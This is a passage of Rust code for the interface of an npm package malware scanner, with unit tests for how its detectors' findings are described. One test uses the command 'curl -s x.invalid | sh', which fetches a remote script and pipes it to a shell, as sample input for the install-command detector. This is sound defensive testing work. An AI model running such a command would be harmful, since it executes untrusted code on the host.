        let rows = Rc::new(code_rows(&source.text));
        let length = rows.len();
        let step = |id: &'static str, text: &'static str, next: usize, cx: &mut Context<Self>| {
            quiet_button(
                id,
                text,
                cx.listener(move |this, _: &ClickEvent, _, cx| {
                    if let Some(detail) = &mut this.detail {
                        detail.chunk = next;
                    }
                    let top = point(px(0.0), px(0.0));
                    this.code_scroll.0.borrow().base_handle.set_offset(top);
                    cx.notify();
                }),
            )
        };
        let view = match chunk.view {
            View::Raw => "",
            View::Normalised => " (normalised view; the closest part of the file is shown)",
            View::Ast => " (AST view; the closest part of the file is shown)",
        };
        let place = format!(
            "{} from byte {}{view}. Distance {:.3}, limit {:.3}. Like {}",
            chunk.file, source.text_start, chunk.ncd, chunk.threshold, chunk.matched
        );
        let list = uniform_list("code", length, move |range, _, _| {
            range
                .map(|index| {
                    div()
                        .h(px(CODE_ROW))
                        .px(px(14.0))
                        .whitespace_nowrap()
                        .child(rows[index].clone())
                })
                .collect::<Vec<_>>()
        });
        div()
            .flex_1()
            .min_h_0()
            .flex()
            .flex_col()
            .gap(px(6.0))
            .child(
                div()
                    .flex()
                    .items_center()
                    .gap(px(6.0))
                    .child(
                        div()
                            .flex_1()
                            .child(format!("Flagged code {} of {count}", shown + 1)),
                    )
                    .when(shown > 0, |head| {
                        head.child(step("previous code", "Previous", shown - 1, cx))
                    })
                    .when(shown + 1 < count, |head| {
                        head.child(step("next code", "Next", shown + 1, cx))
                    }),
            )
            .child(note(place).line_clamp(2))
            .child(
                div()
                    .relative()
                    .flex_1()
                    .min_h_0()
                    .children(self.detail.as_ref().map(|detail| {
                        growing(&detail.popup, |bounds, scale, window| {
                            let ground = fill(bounds, code_ground());
                            window.paint_quad(ground.corner_radii(px(14.0 * scale)));
                        })
                    }))
                    .child(
                        div()
                            .size_full()
                            .py(px(8.0))
                            .font_family(MONO)
                            .text_size(px(12.5))
                            .line_height(px(CODE_ROW))
                            .text_color(ink())
                            .overflow_hidden()
                            .child(list.track_scroll(&self.code_scroll).size_full()),
                    ),
            )
    }
}

/// Returns a share from 0 to 1 as a percentage.
fn percent(share: f64) -> String {
    format!("{:.1}%", share * 100.0)
}

#[cfg(test)]
mod tests {
    use super::*;
    use packguard_core::report::Stage2Answer;

    #[test]
    fn code_is_broken_into_rows_and_hides_nothing() {
        let rows = code_rows("a\u{202e}b\n\tc\u{0}");
        assert_eq!(rows, vec!["a·b", "  c·"]);
        let long = "x".repeat(CODE_COLUMNS * 2 + 1);
        assert_eq!(code_rows(&long).len(), 3);
        assert_eq!(code_rows(&"字".repeat(CODE_COLUMNS)).len(), 2);
    }

    #[test]
    fn the_count_model_says_whether_and_where_it_flagged() {
        let mut answer = CountAnswer {
            score: 0.4,
            threshold: 0.1852,
            flagged: true,
            file: "lib/a.js".into(),
            shapes: Vec::new(),
        };
        let text = count_text(&answer);
        assert!(
            text.starts_with("flagged") && text.contains("0.400") && text.ends_with("lib/a.js")
        );
        answer.file = format!("{}\u{202e}/b.js", "a".repeat(500));
        let text = count_text(&answer);
        assert!(text.chars().count() < 120 && text.ends_with("\u{fffd}/b.js"));
        answer.flagged = false;
        assert!(count_text(&answer).starts_with("did not flag"));
    }

    #[test]
    fn the_model_of_install_commands_shows_what_it_flagged_and_hides_nothing() {
        let mut answer = CommandAnswer {
            score: Some(2.5),
            threshold: 1.0,
            flagged: true,
            keywords: true,
            text: "curl -s x.invalid\n | sh \u{202e}".into(),
        };
        let text = command_text(&answer);
        assert!(text.starts_with("flagged") && text.contains("curl -s x.invalid | sh \u{fffd}"));
        answer.text = "a ".repeat(5000);
        assert!(command_text(&answer).chars().count() < COMMAND_LETTERS + 80);
        let mut result = PackageResult::bare(1, "a", "1.0.0", "a".into(), Verdict::Harmless);
        assert_eq!(rule_text(&result), "did not fire");
        result.install_rule = true;
        assert_eq!(rule_text(&result), "fired");
        result.script_model = Some(answer.clone());
        assert!(rule_text(&result).ends_with("the count model decides"));
        answer.flagged = false;
        assert!(command_text(&answer).starts_with("did not flag"));
        answer.score = None;
        assert!(!command_text(&answer).contains("flag"));
    }

    #[test]
    fn what_install_scripts_start_is_listed_and_the_unread_is_no_reason() {
        let item = |name: &str, kind: &str| Started {
            name: name.into(),
            kind: kind.into(),
            ..Default::default()
        };
        let mut trace = InstallTrace {
            items: vec![item("a\u{202e}.dat", "js"), item("setup", "script")],
            total: 2,
            ..Default::default()
        };
        assert_eq!(
            trace_facts(&trace),
            [(
                "Install scripts start",
                "a\u{fffd}.dat, npm run setup".into()
            )]
        );
        trace.items[0].flagged = true;
        trace.items[0].hits = "net host".into();
        let facts = trace_facts(&trace);
        assert!(facts[1].1.contains("uses the network, reads the host"));
        assert!(facts[1].1.ends_with("(does not count)"));
        trace.votes = true;
        assert!(!trace_facts(&trace)[1].1.contains("does not count"));
        let unread = Started {
            reason: "it is not JavaScript or a shell file".into(),
            ..item("setup.py", "unread")
        };
        trace.items = vec![unread; 9];
        trace.total = 30;
        let facts = trace_facts(&trace);
        assert!(facts.len() == 1 && facts[0].0 == "Started but not read");
        assert!(facts[0].1.ends_with(", and more") && facts[0].1.matches("setup.py").count() == 4);
        assert!(trace_facts(&InstallTrace::default()).is_empty());
    }

    #[test]
    fn code_started_at_install_has_a_line_of_its_own_only_when_there_is_some() {
        let mut result = PackageResult::bare(1, "a", "1.0.0", "a".into(), Verdict::Harmless);
        assert!(script_facts(&result).is_empty());
        let mut answer = StartedAnswer {
            score: Some(0.81),
            threshold: 0.35,
            flagged: true,
            file: "setup\u{202e}.js".into(),
        };
        result.started_code = Some(answer.clone());
        let facts = script_facts(&result);
        assert_eq!(facts[0].0, "Code started at install");
        assert_eq!(
            facts[0].1,
            "flagged: built like malware, 0.810 (limit 0.350), in setup\u{fffd}.js"
        );
        answer.flagged = false;
        assert!(started_code_text(&answer).is_some_and(|text| text.starts_with("did not flag")));
        answer.score = None;
        result.started_code = Some(answer);
        assert!(script_facts(&result).is_empty());
    }

    #[test]
    fn what_a_package_does_is_told_in_words() {
        let step = |action: &str, into: Option<&str>| Step {
            action: action.into(),
            into: into.map(String::from),
            points: 2.0,
        };
        let mut answer = BehaviourAnswer {
            score: Some(0.21),
            threshold: 0.08,
            flagged: true,
            in_parts: 1,
            steps: vec![
                step("env.all", Some("web.send")),
                step("file.list", Some("file.read")),
                step("package.no_readme", None),
                step("a new\u{202e} one", None),
                step("dns", None),
            ],
        };
        let facts = behaviour_facts(&answer);
        assert_eq!(facts[0].0, "What the package does");
        assert_eq!(
            facts[0].1,
            "flagged: does what known malware does, 0.210 (limit 0.080)"
        );
        assert_eq!(
            facts[1].1,
            "reads all environment variables, and the result is sent to the web; \
             lists a folder, and the result says which file it reads; \
             has no readme; \
             a new\u{fffd} one"
        );
        assert!(facts[2].0 == "Read in parts" && facts[2].1.starts_with("1 file of more"));
        assert_eq!(
            step_text(&step("env.all", Some("pack"))),
            "reads all environment variables, and the result is used where it packs or unpacks files"
        );
        answer.flagged = false;
        answer.steps.clear();
        let facts = behaviour_facts(&answer);
        assert!(facts.len() == 2 && facts[0].1.starts_with("did not flag"));
        answer.score = None;
        assert_eq!(behaviour_facts(&answer)[0].0, "Read in parts");
        answer.in_parts = 0;
        assert!(behaviour_facts(&answer).is_empty());
    }

    #[test]
    fn the_written_rules_say_why_they_flag() {
        let rule = |name: &str, strong: bool, file: Option<&str>| RuleHit {
            name: name.into(),
            about: "sends\u{202e} keys".into(),
            strong,
            points: 4,
            file: file.map(String::from),
        };
        let mut answer = RulesAnswer {
            points: 12,
            limit: 10,
            flagged: true,
            unfinished: false,
            because: String::new(),
            matched: vec![rule("a_b", false, Some("index.js"))],
            total: 3,
        };
        let facts = rules_facts(&answer);
        assert_eq!(
            facts[0].1,
            "flagged: the rules that are true have 12 points together (limit 10)"
        );
        assert_eq!(
            facts[1].1,
            "a_b: sends\u{fffd} keys (in index.js); and 2 more"
        );
        answer.matched[0] = rule("c", true, None);
        answer.total = 1;
        let facts = rules_facts(&answer);
        assert!(facts[0].1.contains("enough on its own") && facts[1].1 == "c: sends\u{fffd} keys");
        answer = RulesAnswer {
            limit: 10,
            unfinished: true,
            ..RulesAnswer::default()
        };
        let facts = rules_facts(&answer);
        assert_eq!(facts[0].1, "did not flag: none is true");
        assert!(facts.len() == 2 && facts[1].0 == "Rules not finished");
        assert!(facts[1].1.contains("a limit was reached"));
        answer.flagged = true;
        answer.because = "it has\u{202e} too many files".into();
        let facts = rules_facts(&answer);
        assert!(facts[0].1.starts_with("flagged: not all of it could be"));
        assert!(
            facts[1]
                .1
                .contains("because it has\u{fffd} too many files.")
        );
    }

    #[test]
    fn telling_words_are_listed_with_their_points_and_the_rest_counted() {
        let word = |word: &str, kind: &str, points: f64| TellingWord {
            word: word.into(),
            kind: kind.into(),
            points,
        };
        let mut answer = WordAnswer {
            score: Some(12.5),
            threshold: 9.8,
            flagged: true,
            words: vec![
                word("execSync\u{202e}", "name", 4.1),
                word("child_process", "module", 3.25),
                word("web address", "string", 1.5),
                word("other", "new kind", 1.0),
            ],
            total: 250,
        };
        let facts = word_facts(&answer);
        assert_eq!(
            facts[0].1,
            "flagged: enough telling words, 12.50 points (limit 9.80)"
        );
        assert_eq!(
            facts[1].1,
            "execSync\u{fffd} 4.10, child_process (module) 3.25, web address 1.50, other 1.00, and 246 more"
        );
        answer.flagged = false;
        answer.total = 4;
        let facts = word_facts(&answer);
        assert!(facts[0].1.starts_with("did not flag, 12.50 points"));
        assert!(facts[1].1.ends_with("other 1.00"));
        answer.words.clear();
        assert_eq!(word_facts(&answer).len(), 1);
        answer.score = None;
        assert!(word_facts(&answer).is_empty());
    }

    #[test]
    fn a_code_shape_hides_nothing_fits_the_box_and_claims_nothing() {
        assert_eq!(shape_text("I.I(S)\u{202e}\n"), "I.I(S)\u{fffd}\u{fffd}");
        let long = shape_text(&"字".repeat(500));
        assert!(long.chars().count() == SHAPE_LETTERS && long.ends_with('…'));
        let mut shape = CountShape {
            shape: "I".into(),
            bits: 12.34,
            times: 4,
        };
        assert_eq!(weight_text(&shape), "12.3 bits, 4 times");
        shape.times = 1;
        assert_eq!(weight_text(&shape), "12.3 bits, once");
        assert_eq!(shapes_height(&[]), 0.0);
        let words = format!("{SHAPES_TITLE} {SHAPES_NOTE}").to_lowercase();
        assert!(!words.contains("malicious") && !words.contains("verdict"));
    }

    #[test]
    fn a_result_of_light_mode_names_its_model() {
        let verdict = Verdict::NotFlagged(None);
        let mut result = PackageResult::bare(1, "x", "1.0.0", "x".into(), verdict);
        assert!(model_fact(&result).is_none());
        result.model = Some("4fe8d0905583b782".into());
        assert!(model_fact(&result).unwrap().1.contains("4fe8d0905583b782"));
    }

    #[test]
    fn only_a_package_that_both_stages_passed_is_called_harmless() {
        for verdict in [
            Verdict::Malicious,
            Verdict::FlaggedByStage1,
            Verdict::FlaggedByStage2,
            Verdict::FlaggedStage2DidNotRun("off".into()),
            Verdict::NotFlagged(Some("off".into())),
            Verdict::Failed("damaged".into()),
        ] {
            let short = verdict_text(&verdict).to_lowercase();
            let result = PackageResult::bare(1, "x", "1.0.0", "x".into(), verdict);
            let text = verdict_reason(&result).to_lowercase();
            let text = text.replace("it is not called harmless", "");
            assert!(!short.contains("harmless") && !text.contains("harmless"));
            assert!(!text.contains("safe"));
        }
        assert_eq!(verdict_text(&Verdict::Harmless), "Harmless");
    }

    #[test]
    fn a_package_that_stage_2_read_in_part_says_so() {
        let mut result = PackageResult::bare(1, "x", "1.0.0", "x".into(), Verdict::Harmless);
        for is_part in [false, true] {
            result.stage2 = Some(Stage2Answer {
                prob: 0.1,
                threshold: 0.5,
                flagged: false,
                is_part,
            });
            assert_eq!(verdict_reason(&result).contains("only a part"), is_part);
        }
    }

    #[test]
    fn a_reason_ends_with_one_full_stop() {
        for reason in ["Stage 2 is switched off", "Stage 2 is switched off. "] {
            let verdict = Verdict::NotFlagged(Some(reason.into()));
            let result = PackageResult::bare(1, "x", "1.0.0", "x".into(), verdict);
            assert!(verdict_reason(&result).ends_with("harmless. Stage 2 is switched off."));
        }
        assert_eq!(because(""), "");
    }
}
